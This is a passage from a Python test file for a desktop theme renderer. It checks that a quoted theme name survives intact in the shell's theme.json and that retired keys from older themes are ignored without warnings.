    assert data["dark_fog"] is True


def test_a_theme_name_stays_inert_in_the_shells_json(render_theme, minimal_theme, templates_dir, tmp_path):
    import json
    minimal_theme["name"] = 'Mocha (2026) — "warm"'
    out = _render(render_theme, minimal_theme, templates_dir, tmp_path)
    data = json.loads((out / "quickshell" / "hwe" / "theme.json").read_text())
    assert data["name"] == 'Mocha (2026) — "warm"'


def test_retired_keys_of_older_themes_are_ignored_quietly(render_theme, minimal_theme, capsys):
    """Themes written for HWE before the shell carry waybar/rofi/mako sizes, a
    [ui] table and a rotating border; they must still load, without a warning
    on every apply."""
    minimal_theme["font"] = {"bar": 12, "launcher": 12, "notify": 11}
    minimal_theme["ui"] = {"width": 900}
    minimal_theme["params"] = {"bar_height": 28, "border_gradient": ["#ffffff"], "bar_ws_indicator": "x"}
    assert render_theme.check_values(minimal_theme) == []
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert "bar" not in ctx["font"]
    assert capsys.readouterr().err == ""
